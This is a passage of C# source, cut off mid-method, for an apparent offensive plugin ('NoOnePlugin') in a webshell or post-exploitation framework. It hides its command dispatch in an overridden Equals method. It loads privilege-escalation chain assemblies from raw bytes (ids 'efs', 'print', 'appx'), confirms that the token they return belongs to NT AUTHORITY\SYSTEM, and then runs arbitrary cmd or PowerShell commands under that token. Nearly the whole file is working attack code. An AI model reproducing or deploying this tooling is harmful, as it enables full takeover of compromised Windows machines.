using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Globalization;
using System.IO;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Security.Cryptography;
using System.Text;
using System.Threading;
#if NET8_0_OR_GREATER
using System.Runtime.Loader;
#endif

public sealed class NoOnePlugin
{
    public override bool Equals(object obj)
    {
        if (object.ReferenceEquals(this, obj)) return true;
        object[] context = obj as object[];
        if (context == null || context.Length < 1) return false;
        string operation = context[0] as string;
        if (operation == "close")
        {
            PrivRuntime.ReleaseAll();
            return true;
        }
        if (operation != "exec" || context.Length < 3) return false;
        Dictionary<string, object> args = context[1] as Dictionary<string, object>;
        Dictionary<string, object> output = context[2] as Dictionary<string, object>;
        if (args == null || output == null) return false;
        string action = PrivValues.String(args, "action", "").Trim().ToLowerInvariant();
        try
        {
            if (action == "elevate") PrivRuntime.Elevate(args, output);
            else if (action == "status") PrivRuntime.Status(args, output);
            else if (action == "exec") PrivRuntime.Exec(args, output);
            else if (action == "unelevate") PrivRuntime.Unelevate(output);
            else PrivOutput.Error(output, "invalid_action", "unknown privilege action: " + action);
        }
        catch (Exception ex)
        {
            PrivOutput.Error(output, "exec_failed", PrivErrors.Describe(ex));
        }
        return true;
    }

    public override int GetHashCode()
    {
        return 0x50524956;
    }
}

internal sealed class PrivCapability
{
    internal string ID;
    internal IntPtr Token;
    internal string Identity;
    internal string Scope;
    internal string Technique;
    internal string ExecutorKind;
    internal long CreatedAtUnixMS;
}

internal sealed class PrivChainAssembly
{
    internal Assembly Assembly;
    internal string SHA256Hex;
    internal object LoadContext;
}

internal sealed class PrivChainReloadRequiredException : Exception
{
    internal PrivChainReloadRequiredException(string message) : base(message) { }
}

internal static class PrivRuntime
{
    private const int ChainMaxBytes = 48 * 1024;
    private const int DefaultTimeoutMS = 10000;
    private const int MaxTimeoutMS = 25000;
    private const int MaxStdoutBytes = 256 * 1024;
    private const int MaxStderrBytes = 128 * 1024;
    private static readonly string[] KnownChainIDs = new string[]
    {
        "priv.chain.efs",
        "priv.chain.print",
        "priv.chain.appx"
    };

    private static readonly object capabilityLock = new object();
    private static readonly object elevateLock = new object();
    private static bool elevateInProgress;
    private static readonly Dictionary<string, PrivCapability> capabilities = new Dictionary<string, PrivCapability>();
    private static readonly Dictionary<string, PrivChainAssembly> chainAssemblies = new Dictionary<string, PrivChainAssembly>(StringComparer.OrdinalIgnoreCase);

    internal static void Elevate(Dictionary<string, object> args, Dictionary<string, object> output)
    {
        if (!Monitor.TryEnter(elevateLock))
        {
            PrivOutput.Error(output, "worker_busy", "another elevation is already running");
            return;
        }
        try
        {
            lock (capabilityLock)
            {
                elevateInProgress = true;
                PrivValidateExpiredLocked();
                if (capabilities.Count > 0)
                {
                    PrivOutput.Error(output, "already_elevated", "an active elevated capability already exists");
                    return;
                }
            }

            string chainID = PrivValues.String(args, "chain_id", "").Trim();
            byte[] chainPayload = PrivValues.Bytes(args, "chain_payload");
            if (chainID.Length == 0)
            {
                PrivOutput.Error(output, "invalid_argument", "chain_id is required");
                return;
            }
            if (!IsKnownChainID(chainID))
            {
                PrivOutput.Error(output, "invalid_argument", "unknown privilege chain: " + chainID);
                return;
            }
            if (chainPayload == null || chainPayload.Length == 0)
            {
                PrivOutput.Error(output, "invalid_argument", "chain_payload is required");
                return;
            }
            if (chainPayload.Length > ChainMaxBytes)
            {
                PrivOutput.Error(output, "chain_too_large", "chain payload exceeds 48 KiB");
                return;
            }
            int timeoutMS = PrivValues.Int(args, "timeout_ms", 6500);
            if (timeoutMS < 500) timeoutMS = 500;
            if (timeoutMS > 7500) timeoutMS = 7500;

            Type chainType;
            try
            {
                PrivChainAssembly loaded = LoadChain(chainID, chainPayload);
                chainType = loaded.Assembly.GetType("NoOnePrivChain", false);
            }
            catch (PrivChainReloadRequiredException ex)
            {
                PrivOutput.Error(output, "chain_reload_required", ex.Message);
                return;
            }
            catch (Exception ex)
            {
                PrivOutput.Error(output, "chain_failed", PrivErrors.Describe(ex));
                return;
            }
            if (chainType == null)
            {
                PrivOutput.Error(output, "chain_failed", "chain entry type NoOnePrivChain was not found");
                return;
            }
            object chainInstance;
            MethodInfo equalsMethod;
            try
            {
                chainInstance = Activator.CreateInstance(chainType);
                equalsMethod = chainType.GetMethod("Equals", new Type[] { typeof(object) });
            }
            catch (Exception ex)
            {
                PrivOutput.Error(output, "chain_failed", PrivErrors.Describe(ex));
                return;
            }
            if (chainInstance == null || equalsMethod == null)
            {
                PrivOutput.Error(output, "chain_failed", "chain entry type does not implement Equals(object)");
                return;
            }

            Dictionary<string, object> chainOutput = new Dictionary<string, object>();
            IntPtr returnedToken = IntPtr.Zero;
            IntPtr primaryToken = IntPtr.Zero;
            try
            {
                object invoked = InvokeChain(equalsMethod, chainInstance, new object[] { "run", chainOutput, timeoutMS });
                if (!(invoked is bool) || !(bool)invoked)
                {
                    PrivOutput.Error(output, "chain_failed", "chain rejected the run action");
                    return;
                }
                if (!PrivValues.Bool(chainOutput, "ok", false))
                {
                    string code = PrivValues.String(chainOutput, "error_code", "chain_failed");
                    string message = PrivValues.String(chainOutput, "error_message", "chain returned no error message");
                    if (code.Length == 0) code = "chain_failed";
                    PrivOutput.Error(output, code, message);
                    return;
                }
                long rawHandle = PrivValues.Long(chainOutput, "token_handle", 0);
                if (rawHandle == 0)
                {
                    PrivOutput.Error(output, "token_stale", "chain returned an empty token handle");
                    return;
                }
                returnedToken = new IntPtr(rawHandle);
                uint duplicateError;
                if (!PrivNative.DuplicateTokenEx(returnedToken, PrivNative.TokenAllAccess, IntPtr.Zero, PrivNative.SecurityImpersonation, PrivNative.TokenPrimary, out primaryToken))
                {
                    duplicateError = (uint)Marshal.GetLastWin32Error();
                    PrivOutput.Error(output, "token_stale", "DuplicateTokenEx failed: " + duplicateError);
                    return;
                }
                string tokenSID;
                if (!PrivToken.IsSystemPrimary(primaryToken, out tokenSID))
                {
                    PrivOutput.Error(output, "token_stale", "duplicated token is not a SYSTEM primary token");
                    return;
                }
                string capabilityID = PrivValues.RandomHex(16);
                PrivCapability capability = new PrivCapability();
                capability.ID = capabilityID;
                capability.Token = primaryToken;
                capability.Identity = "NT AUTHORITY\\SYSTEM";
                capability.Scope = "host";
                capability.Technique = PrivValues.String(chainOutput, "technique", "");
                capability.ExecutorKind = "windows_token";
                capability.CreatedAtUnixMS = PrivValues.NowUnixMS();
                primaryToken = IntPtr.Zero;
                lock (capabilityLock)
                {
                    capabilities[capabilityID] = capability;
                }
                PrivOutput.Success(output);
                output["capability_id"] = capabilityID;
                output["identity"] = capability.Identity;
                output["scope"] = capability.Scope;
                output["technique"] = capability.Technique;
                output["executor_kind"] = capability.ExecutorKind;
                output["idle_expires_at"] = (long)0;
                output["status"] = "elevated";
            }
            catch (Exception ex)
            {
                PrivOutput.Error(output, "chain_failed", PrivErrors.Describe(ex));
            }
            finally
            {
                if (primaryToken != IntPtr.Zero) PrivNative.CloseHandle(primaryToken);
                if (returnedToken != IntPtr.Zero) PrivNative.CloseHandle(returnedToken);
                CloseChain(equalsMethod, chainInstance);
            }
        }
        finally
        {
            lock (capabilityLock)
            {
                elevateInProgress = false;
            }
            Monitor.Exit(elevateLock);
        }
    }

    internal static void Status(Dictionary<string, object> args, Dictionary<string, object> output)
    {
        string capabilityID = PrivValues.String(args, "capability_id", "").Trim();
        lock (capabilityLock)
        {
            if (capabilityID.Length == 0)
            {
                PrivValidateExpiredLocked();
                if (capabilities.Count == 1)
                {
                    foreach (PrivCapability active in capabilities.Values)
                    {
                        PrivOutput.Success(output);
                        output["status"] = "elevated";
                        output["valid"] = true;
                        AddCapabilityMetadata(output, active);
                        return;
                    }
                }
                if (elevateInProgress)
                {
                    PrivOutput.Success(output);
                    output["status"] = "elevating";
                    output["valid"] = false;
                    output["busy"] = true;
                    return;
                }
                PrivOutput.Success(output);
                output["status"] = capabilities.Count == 0 ? "none" : "elevated";
                output["valid"] = capabilities.Count > 0;
                return;
            }
            PrivCapability capability;
            if (!capabilities.TryGetValue(capabilityID, out capability))
            {
                PrivOutput.Error(output, "capability_expired", "capability does not exist in this process");
                output["status"] = "expired";
                output["valid"] = false;
                return;
            }
            string reason;
            if (!PrivToken.Validate(capability.Token, out reason))
            {
                ReleaseCapabilityLocked(capabilityID, capability);
                PrivOutput.Error(output, "token_stale", reason);
                output["status"] = "expired";
                output["valid"] = false;
                return;
            }
            PrivOutput.Success(output);
            output["status"] = "elevated";
            output["valid"] = true;
            AddCapabilityMetadata(output, capability);
        }
    }

    internal static void Exec(Dictionary<string, object> args, Dictionary<string, object> output)
    {
        string capabilityID = PrivValues.String(args, "capability_id", "").Trim();
        string command = PrivValues.String(args, "cmd", "").Trim();
        string cwdArgument = PrivValues.String(args, "cwd", "").Trim();
        string shell = PrivValues.String(args, "shell", "auto").Trim().ToLowerInvariant();
        int timeoutMS = PrivValues.Int(args, "timeout_ms", DefaultTimeoutMS);
        if (timeoutMS < 500) timeoutMS = 500;
        if (timeoutMS > MaxTimeoutMS) timeoutMS = MaxTimeoutMS;
        if (command.Length == 0)
        {
            PrivOutput.Error(output, "invalid_command", "command is required");
            return;
        }
        if (shell.Length == 0 || shell == "auto" || shell == "cmd")
        {
            shell = "cmd";
        }
        else if (shell != "powershell")
        {
            PrivOutput.Error(output, "invalid_shell", "shell must be auto, cmd, or powershell on Windows");
            return;
        }

        IntPtr token = IntPtr.Zero;
        lock (capabilityLock)
        {
            PrivCapability capability;
            if (!capabilities.TryGetValue(capabilityID, out capability))
            {
                PrivOutput.Error(output, "capability_expired", "capability does not exist in this process");
                return;
            }
            string reason;
            if (!PrivToken.Validate(capability.Token, out reason))
            {
                ReleaseCapabilityLocked(capabilityID, capability);
                PrivOutput.Error(output, "token_stale", reason);
                return;
            }
            if (!PrivNative.DuplicateTokenEx(capability.Token, PrivNative.TokenAllAccess, IntPtr.Zero, PrivNative.SecurityImpersonation, PrivNative.TokenPrimary, out token))
            {
                string duplicateReason = "duplicate capability token failed: " + Marshal.GetLastWin32Error();
                if (!PrivToken.Validate(capability.Token, out reason))
                {
                    ReleaseCapabilityLocked(capabilityID, capability);
                    PrivOutput.Error(output, "token_stale", duplicateReason);
                }
                else
                {
                    PrivOutput.Error(output, "executor_lost", duplicateReason);
                }
                return;
            }
        }
        try
        {
            string cwd = cwdArgument.Length > 0 ? cwdArgument : Environment.CurrentDirectory;
            try { cwd = Path.GetFullPath(cwd); } catch { }
            if (!PrivFs.DirectoryExistsAsToken(token, cwd))
            {
                PrivOutput.Error(output, "invalid_cwd", "working directory does not exist: " + cwdArgument);
                return;
            }
            if (PrivShell.IsStandaloneCd(command))
            {
                RunBuiltinCD(command, token, cwd, shell, output);
                return;
            }
            PrivProcess.Run(token, command, cwd, shell, timeoutMS, output);
        }
        finally
        {
            PrivNative.CloseHandle(token);
        }
    }

    internal static void Unelevate(Dictionary<string, object> output)
    {
        if (!Monitor.TryEnter(elevateLock))
        {
            PrivOutput.Error(output, "worker_busy", "an elevation is currently running");
            output["status"] = "elevating";
            output["retryable"] = true;
            return;
        }
        try
        {
            int released = 0;
            lock (capabilityLock)
            {
                List<string> keys = new List<string>(capabilities.Keys);
                for (int i = 0; i < keys.Count; i++)
                {
                    PrivCapability capability = capabilities[keys[i]];
                    ReleaseCapabilityLocked(keys[i], capability);
                    released++;
                }
            }
            PrivOutput.Success(output);
            output["status"] = "none";
            output["released"] = released;
        }
        finally
        {
            Monitor.Exit(elevateLock);
        }
    }

    internal static void ReleaseAll()
    {
        lock (capabilityLock)
        {
            List<string> keys = new List<string>(capabilities.Keys);
            for (int i = 0; i < keys.Count; i++) ReleaseCapabilityLocked(keys[i], capabilities[keys[i]]);
            List<string> chainKeys = new List<string>(chainAssemblies.Keys);
            for (int i = 0; i < chainKeys.Count; i++)
            {
                PrivChainAssembly assembly = chainAssemblies[chainKeys[i]];
                UnloadChainContext(assembly.LoadContext);
                chainAssemblies.Remove(chainKeys[i]);
            }
        }
    }

    private static void ReleaseCapabilityLocked(string capabilityID, PrivCapability capability)
    {
        if (capability != null && capability.Token != IntPtr.Zero)
        {
            PrivNative.CloseHandle(capability.Token);
            capability.Token = IntPtr.Zero;
        }
        capabilities.Remove(capabilityID);
    }

    private static void PrivValidateExpiredLocked()
    {
        List<string> keys = new List<string>(capabilities.Keys);
        for (int i = 0; i < keys.Count; i++)
        {
            PrivCapability capability = capabilities[keys[i]];
            string reason;
            if (!PrivToken.Validate(capability.Token, out reason)) ReleaseCapabilityLocked(keys[i], capability);
        }
    }

    private static void AddCapabilityMetadata(Dictionary<string, object> output, PrivCapability capability)
    {
        output["capability_id"] = capability.ID;
        output["identity"] = capability.Identity;
        output["scope"] = capability.Scope;
        output["technique"] = capability.Technique;
        output["executor_kind"] = capability.ExecutorKind;
        output["idle_expires_at"] = (long)0;
    }

    private static PrivChainAssembly LoadChain(string chainID, byte[] payload)
    {
        string hash;
        using (SHA256 sha = SHA256.Create())
        {
            byte[] digest = sha.ComputeHash(payload);
            StringBuilder builder = new StringBuilder(digest.Length * 2);
            for (int i = 0; i < digest.Length; i++) builder.Append(digest[i].ToString("x2", CultureInfo.InvariantCulture));
            hash = builder.ToString();
        }
        lock (capabilityLock)
        {
            PrivChainAssembly cached;
            if (chainAssemblies.TryGetValue(chainID, out cached))
            {
                if (cached.SHA256Hex == hash) return cached;
                UnloadChainContext(cached.LoadContext);
                chainAssemblies.Remove(chainID);
                if (!SupportsCollectibleChainUnload())
                {
                    throw new PrivChainReloadRequiredException("chain " + chainID + " is already loaded with a different payload; reload the target process before retrying");
                }
            }
            PrivChainAssembly loaded = new PrivChainAssembly();
            loaded.SHA256Hex = hash;
            loaded.Assembly = LoadChainAssembly(payload, out loaded.LoadContext);
            chainAssemblies[chainID] = loaded;
            return loaded;
        }
    }

    private static bool IsKnownChainID(string chainID)
    {
        for (int i = 0; i < KnownChainIDs.Length; i++)
        {
            if (string.Equals(KnownChainIDs[i], chainID, StringComparison.OrdinalIgnoreCase)) return true;
        }
        return false;
    }

    private static Assembly LoadChainAssembly(byte[] payload, out object loadContext)
    {
#if NET8_0_OR_GREATER
        AssemblyLoadContext context = new AssemblyLoadContext("noone-priv-chain-" + Guid.NewGuid().ToString("N"), true);
        try
        {
            using (MemoryStream stream = new MemoryStream(payload, false))
            {
                Assembly assembly = context.LoadFromStream(stream);
                loadContext = context;
                return assembly;
            }
        }
        catch
        {
            context.Unload();
            throw;
        }
#else
        loadContext = null;
        return Assembly.Load(payload);
#endif
    }

    private static bool SupportsCollectibleChainUnload()
    {
#if NET8_0_OR_GREATER
        return true;
#else
        return false;
#endif
    }

    private static void UnloadChainContext(object loadContext)
    {
#if NET8_0_OR_GREATER
        AssemblyLoadContext context = loadContext as AssemblyLoadContext;
        if (context != null) context.Unload();
#else
        loadContext = null;
#endif
    }

    private static object InvokeChain(MethodInfo method, object instance, object[] arguments)
    {
        try
        {
            return method.Invoke(instance, new object[] { arguments });
        }
        catch (TargetInvocationException ex)
        {
            if (ex.InnerException != null) throw ex.InnerException;
            throw;
        }
    }

    private static void CloseChain(MethodInfo method, object instance)
    {
        if (method == null || instance == null) return;
        try { InvokeChain(method, instance, new object[] { "close" }); } catch { }
    }

    private static void RunBuiltinCD(string command, IntPtr token, string cwd, string shell, Dictionary<string, object> output)
    {
        long started = PrivValues.NowUnixMS();
        string target = PrivShell.ExtractCDTarget(command);
        string nextDirectory;
        if (target.Length == 0 || target == "~")
        {
            nextDirectory = Environment.GetEnvironmentVariable("HOME");
            if (string.IsNullOrEmpty(nextDirectory)) nextDirectory = Environment.GetEnvironmentVariable("USERPROFILE");
            if (string.IsNullOrEmpty(nextDirectory)) nextDirectory = cwd;
        }
        else
        {
            nextDirectory = Path.IsPathRooted(target) ? target : Path.Combine(cwd, target);
        }
        try { nextDirectory = Path.GetFullPath(nextDirectory); } catch { }
        bool exists = PrivFs.DirectoryExistsAsToken(token, nextDirectory);
        PrivOutput.Success(output);
        output["exit_code"] = exists ? 0 : 1;
        output["stdout"] = new byte[0];
        output["stderr"] = Encoding.UTF8.GetBytes(exists ? "" : "cd: no such directory: " + target + "\n");
        output["cwd"] = exists ? nextDirectory : cwd;
        output["shell"] = shell;
        output["backend"] = "builtin-cd";
        output["duration_ms"] = PrivValues.NowUnixMS() - started;
        output["truncated"] = false;
        output["timed_out"] = false;
        PrivProcess.PutCharset(output);
    }
}

internal static class PrivProcess
{
    private const int MaxStdoutBytes = 256 * 1024;
    private const int MaxStderrBytes = 128 * 1024;

    private sealed class PipeSet
    {
        internal IntPtr StdinRead = IntPtr.Zero;
        internal IntPtr StdinWrite = IntPtr.Zero;
        internal IntPtr StdoutRead = IntPtr.Zero;
        internal IntPtr StdoutWrite = IntPtr.Zero;
        internal IntPtr StderrRead = IntPtr.Zero;
        internal IntPtr StderrWrite = IntPtr.Zero;

        internal void CloseChildEnds()
        {
            Close(ref StdinRead);
            Close(ref StdoutWrite);
            Close(ref StderrWrite);
        }

        internal void CloseAll()
        {
            CloseChildEnds();
            Close(ref StdinWrite);
            Close(ref StdoutRead);
            Close(ref StderrRead);
        }

        internal void DetachStdoutRead(out IntPtr handle)
        {
            handle = StdoutRead;
            StdoutRead = IntPtr.Zero;
        }

        internal void DetachStderrRead(out IntPtr handle)
        {
            handle = StderrRead;
            StderrRead = IntPtr.Zero;
        }

        private static void Close(ref IntPtr handle)
        {
            if (handle != IntPtr.Zero && handle != new IntPtr(-1))
            {
                PrivNative.CloseHandle(handle);
                handle = IntPtr.Zero;
            }
        }
    }

    internal static void Run(IntPtr token, string command, string cwd, string shell, int timeoutMS, Dictionary<string, object> output)
    {
        long started = Stopwatch.GetTimestamp();
        PipeSet pipes = new PipeSet();
        PrivNative.ProcessInformation info = new PrivNative.ProcessInformation();
        bool processCreated = false;
        int processError = 0;
        int withTokenError = 0;
        string backend = "";
        IntPtr attributeList = IntPtr.Zero;
        IntPtr handleList = IntPtr.Zero;
        IntPtr job = IntPtr.Zero;
        bool jobAssigned = false;
        bool processReaped = false;
        bool attributeListInitialized = false;
        try
        {
            PrivToken.EnableProcessPrivileges();
            if (!CreatePipes(pipes)) throw new InvalidOperationException("CreatePipe failed: " + Marshal.GetLastWin32Error());
            string applicationName;
            string commandLine = BuildCommandLine(command, shell, out applicationName);
            PrivNative.StartupInfoEx startup = CreateStartupInfoEx(pipes, out attributeList, out handleList, out attributeListInitialized);
            StringBuilder mutableCommand = new StringBuilder(commandLine, commandLine.Length + 1);
            bool created = PrivNative.CreateProcessWithTokenW(
                token,
                0,
                applicationName,
                mutableCommand,
                PrivNative.ExtendedStartupInfoPresent | PrivNative.CreateNoWindow | PrivNative.CreateSuspended,
                IntPtr.Zero,
                cwd,
                ref startup,
                out info);
            if (created)
            {
                backend = "CreateProcessWithTokenW";
            }
            else
            {
                withTokenError = Marshal.GetLastWin32Error();
                mutableCommand = new StringBuilder(commandLine, commandLine.Length + 1);
                info = new PrivNative.ProcessInformation();
                created = PrivNative.CreateProcessAsUserW(
                    token,
                    applicationName,
                    mutableCommand,
                    IntPtr.Zero,
                    IntPtr.Zero,
                    true,
                    PrivNative.ExtendedStartupInfoPresent | PrivNative.CreateNoWindow | PrivNative.CreateSuspended,
                    IntPtr.Zero,
                    cwd,
                    ref startup,
                    out info);
                if (created) backend = "CreateProcessAsUserW";
                else processError = Marshal.GetLastWin32Error();
            }
            pipes.CloseChildEnds();
            if (!created)
            {
                string message = "create elevated process failed: CreateProcessWithTokenW=" + withTokenError + ", CreateProcessAsUserW=" + processError;
                PrivOutput.Error(output, "exec_failed", message);
                output["exit_code"] = -1;
                output["stdout"] = new byte[0];
                output["stderr"] = new byte[0];
                output["cwd"] = cwd;
                output["shell"] = shell;
                output["backend"] = backend;
                output["duration_ms"] = StopwatchElapsedMS(started);
                output["timed_out"] = false;
                output["truncated"] = false;
                PutCharset(output);
                return;
            }
            processCreated = true;
            job = CreateProcessJob();
            if (job != IntPtr.Zero)
            {
                jobAssigned = PrivNative.AssignProcessToJobObject(job, info.Process);
            }
            uint resume = PrivNative.ResumeThread(info.Thread);
            if (resume == unchecked((uint)-1))
                throw new InvalidOperationException("ResumeThread failed: " + Marshal.GetLastWin32Error());
            PrivNative.CloseHandle(info.Thread);
            info.Thread = IntPtr.Zero;
            PrivNative.CloseHandle(pipes.StdinWrite);
            pipes.StdinWrite = IntPtr.Zero;

            StreamBuffer stdout = new StreamBuffer(MaxStdoutBytes);
            StreamBuffer stderr = new StreamBuffer(MaxStderrBytes);
            Thread outThread = new Thread(delegate(object state) { stdout.DrainAndClose((IntPtr)state); });
            Thread errThread = new Thread(delegate(object state) { stderr.DrainAndClose((IntPtr)state); });
            outThread.IsBackground = true;
            errThread.IsBackground = true;
            IntPtr stdoutRead;
            IntPtr stderrRead;
            pipes.DetachStdoutRead(out stdoutRead);
            try
            {
                outThread.Start(stdoutRead);
            }
            catch
            {
                if (stdoutRead != IntPtr.Zero) PrivNative.CloseHandle(stdoutRead);
                throw;
            }
            pipes.DetachStderrRead(out stderrRead);
            try
            {
                errThread.Start(stderrRead);
            }
            catch
            {
                if (stderrRead != IntPtr.Zero) PrivNative.CloseHandle(stderrRead);
                throw;
            }

            uint wait = PrivNative.WaitForSingleObject(info.Process, (uint)timeoutMS);
            bool timedOut = wait == PrivNative.WaitTimeout;
            if (timedOut)
            {
                if (jobAssigned) PrivNative.TerminateJobObject(job, 124);
                else PrivNative.TerminateProcess(info.Process, 124);
                PrivNative.WaitForSingleObject(info.Process, 1000);
            }
            else
            {
                PrivNative.WaitForSingleObject(info.Process, 500);
            }
            processReaped = true;
            JoinDrainThread(outThread, 600);
            JoinDrainThread(errThread, 600);

            output["stdout"] = stdout.ToArray();
            output["stderr"] = stderr.ToArray();
            output["cwd"] = cwd;
            output["shell"] = shell;
            output["backend"] = backend;
            output["truncated"] = stdout.Truncated || stderr.Truncated;
            output["timed_out"] = timedOut;
            output["duration_ms"] = StopwatchElapsedMS(started);
            PutCharset(output);
            if (timedOut)
            {
                PrivOutput.Error(output, "exec_timeout", "command exceeded timeout (" + timeoutMS + " ms)");
                output["exit_code"] = 124;
                return;
            }
            uint exitCode;
            if (!PrivNative.GetExitCodeProcess(info.Process, out exitCode))
            {
                PrivOutput.Error(output, "executor_lost", "GetExitCodeProcess failed: " + Marshal.GetLastWin32Error());
                output["exit_code"] = -1;
                return;
            }
            PrivOutput.Success(output);
            output["exit_code"] = unchecked((int)exitCode);
        }
        catch (Exception ex)
        {
            PrivOutput.Error(output, "exec_failed", PrivErrors.Describe(ex));
            output["exit_code"] = -1;
            output["stdout"] = new byte[0];
            output["stderr"] = new byte[0];
            output["cwd"] = cwd;
            output["shell"] = shell;
            output["backend"] = backend;
            output["truncated"] = false;
            output["timed_out"] = false;
            output["duration_ms"] = StopwatchElapsedMS(started);
            PutCharset(output);
        }
        finally
        {
            if (attributeListInitialized) PrivNative.DeleteProcThreadAttributeList(attributeList);
            if (attributeList != IntPtr.Zero) Marshal.FreeHGlobal(attributeList);
            if (handleList != IntPtr.Zero) Marshal.FreeHGlobal(handleList);
            if (processCreated && !processReaped)
            {
                if (jobAssigned) PrivNative.TerminateJobObject(job, 1);
                else PrivNative.TerminateProcess(info.Process, 1);
                PrivNative.WaitForSingleObject(info.Process, 500);
            }
            if (job != IntPtr.Zero) PrivNative.CloseHandle(job);
            pipes.CloseAll();
            if (processCreated)
            {
                if (info.Process != IntPtr.Zero) PrivNative.CloseHandle(info.Process);
            }
            if (info.Thread != IntPtr.Zero) PrivNative.CloseHandle(info.Thread);
        }
    }

    private static IntPtr CreateProcessJob()
    {
        IntPtr job = PrivNative.CreateJobObject(IntPtr.Zero, null);
        if (job == IntPtr.Zero) return IntPtr.Zero;
        PrivNative.JobObjectExtendedLimitInformation limits = new PrivNative.JobObjectExtendedLimitInformation();
        limits.BasicLimitInformation.LimitFlags = PrivNative.JobObjectLimitKillOnJobClose;
        if (!PrivNative.SetInformationJobObject(
            job,
            PrivNative.JobObjectExtendedLimitInformationClass,
            ref limits,
            Marshal.SizeOf(typeof(PrivNative.JobObjectExtendedLimitInformation))))
        {
            PrivNative.CloseHandle(job);
            return IntPtr.Zero;
        }
        return job;
    }

    private static PrivNative.StartupInfoEx CreateStartupInfoEx(PipeSet pipes, out IntPtr attributeList, out IntPtr handleList, out bool attributeListInitialized)
    {
        attributeList = IntPtr.Zero;
        handleList = IntPtr.Zero;
        attributeListInitialized = false;
        IntPtr size = IntPtr.Zero;
        PrivNative.InitializeProcThreadAttributeList(IntPtr.Zero, 1, 0, ref size);
        if (size == IntPtr.Zero)
            throw new InvalidOperationException("InitializeProcThreadAttributeList sizing failed: " + Marshal.GetLastWin32Error());
        attributeList = Marshal.AllocHGlobal(size);
        if (!PrivNative.InitializeProcThreadAttributeList(attributeList, 1, 0, ref size))
            throw new InvalidOperationException("InitializeProcThreadAttributeList failed: " + Marshal.GetLastWin32Error());
        attributeListInitialized = true;
        handleList = Marshal.AllocHGlobal(IntPtr.Size * 3);
        Marshal.WriteIntPtr(handleList, 0, pipes.StdinRead);
        Marshal.WriteIntPtr(handleList, IntPtr.Size, pipes.StdoutWrite);
        Marshal.WriteIntPtr(handleList, IntPtr.Size * 2, pipes.StderrWrite);
        if (!PrivNative.UpdateProcThreadAttribute(
            attributeList,
            0,
            new IntPtr(PrivNative.ProcThreadAttributeHandleList),
            handleList,
            new IntPtr(IntPtr.Size * 3),
            IntPtr.Zero,
            IntPtr.Zero))
            throw new InvalidOperationException("UpdateProcThreadAttribute failed: " + Marshal.GetLastWin32Error());
        PrivNative.StartupInfoEx startup = new PrivNative.StartupInfoEx();
        startup.StartupInfo.Size = Marshal.SizeOf(typeof(PrivNative.StartupInfoEx));
        startup.StartupInfo.Flags = PrivNative.StartUseStdHandles;
        startup.StartupInfo.StdInput = pipes.StdinRead;
        startup.StartupInfo.StdOutput = pipes.StdoutWrite;
        startup.StartupInfo.StdError = pipes.StderrWrite;
        startup.AttributeList = attributeList;
        return startup;
    }

    private static bool CreatePipes(PipeSet pipes)
    {
        if (!CreateInheritablePipe(out pipes.StdinRead, out pipes.StdinWrite, false)) return false;
        if (!CreateInheritablePipe(out pipes.StdoutRead, out pipes.StdoutWrite, true)) return false;
        if (!CreateInheritablePipe(out pipes.StderrRead, out pipes.StderrWrite, true)) return false;
        return true;
    }

    private static bool CreateInheritablePipe(out IntPtr read, out IntPtr write, bool inheritableRead)
    {
        read = IntPtr.Zero;
        write = IntPtr.Zero;
        PrivNative.SecurityAttributes attributes = new PrivNative.SecurityAttributes();
        attributes.Length = Marshal.SizeOf(typeof(PrivNative.SecurityAttributes));
        attributes.InheritHandle = 1;
        if (!PrivNative.CreatePipe(out read, out write, ref attributes, 0)) return false;
        IntPtr parentEnd = inheritableRead ? read : write;
        if (!PrivNative.SetHandleInformation(parentEnd, PrivNative.HandleFlagInherit, 0))
        {
            PrivNative.CloseHandle(read);
            PrivNative.CloseHandle(write);
            read = IntPtr.Zero;
            write = IntPtr.Zero;
            return false;
        }
        return true;
    }

    private static string BuildCommandLine(string command, string shell, out string applicationName)
    {
        if (shell == "powershell")
        {
            string system = Environment.GetFolderPath(Environment.SpecialFolder.System);
            applicationName = Path.Combine(system, @"WindowsPowerShell\v1.0\powershell.exe");
            string encoded = Convert.ToBase64String(Encoding.Unicode.GetBytes(command));
            return "\"" + applicationName + "\" -NoProfile -NonInteractive -EncodedCommand " + encoded;
        }
        applicationName = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.System), "cmd.exe");
        return "\"" + applicationName + "\" /d /c " + command;
    }

    internal static void PutCharset(Dictionary<string, object> output)
    {
        try
        {
            string charset = Encoding.Default.WebName;
            if (!string.IsNullOrEmpty(charset)) output["charset"] = charset;
        }
        catch { }
    }

    private static void JoinDrainThread(Thread thread, int timeoutMS)
    {
        try { if (thread != null) thread.Join(timeoutMS); } catch { }
    }

    private static long StopwatchElapsedMS(long started)
    {
        long frequency = Stopwatch.Frequency;
        long elapsed = Stopwatch.GetTimestamp() - started;
        if (frequency <= 0) return 0;
        return elapsed * 1000 / frequency;
    }
}

internal sealed class StreamBuffer
{
    private readonly MemoryStream buffer = new MemoryStream();
    private readonly int maxBytes;
    internal volatile bool Truncated;

    internal StreamBuffer(int maxBytes)
    {
        this.maxBytes = maxBytes;
    }

    internal void DrainAndClose(IntPtr handle)
    {
        try
        {
            byte[] chunk = new byte[8192];
            while (true)
            {
                int read;
                if (!PrivNative.ReadFile(handle, chunk, chunk.Length, out read, IntPtr.Zero) || read <= 0) break;
                lock (buffer)
                {
                    int remaining = maxBytes - (int)buffer.Length;
                    if (remaining > 0)
                    {
                        int write = read <= remaining ? read : remaining;
                        buffer.Write(chunk, 0, write);
                        if (read > remaining) Truncated = true;
                    }
                    else
                    {
                        Truncated = true;
                    }
                }
            }
        }
        catch { }
        finally
        {
            if (handle != IntPtr.Zero && handle != new IntPtr(-1)) PrivNative.CloseHandle(handle);
        }
    }

    internal byte[] ToArray()
    {
        lock (buffer) return buffer.ToArray();
    }
}

internal static class PrivShell
{
    internal static bool IsStandaloneCd(string command)
    {
        if (command == "cd") return true;
        if (!command.StartsWith("cd ")) return false;
        return command.IndexOf("&&", StringComparison.Ordinal) < 0
            && command.IndexOf("||", StringComparison.Ordinal) < 0
            && command.IndexOf(';') < 0
            && command.IndexOf('|') < 0
            && command.IndexOf('\n') < 0;
    }

    internal static string ExtractCDTarget(string command)
    {
        if (command.Length <= 2) return "";
        string value = command.Substring(2).Trim();
        if (value.Length >= 2 && ((value[0] == '"' && value[value.Length - 1] == '"') || (value[0] == '\'' && value[value.Length - 1] == '\'')))
            value = value.Substring(1, value.Length - 2);
        return value;
    }
}

internal static class PrivFs
{
    internal static bool DirectoryExistsAsToken(IntPtr token, string path)
    {
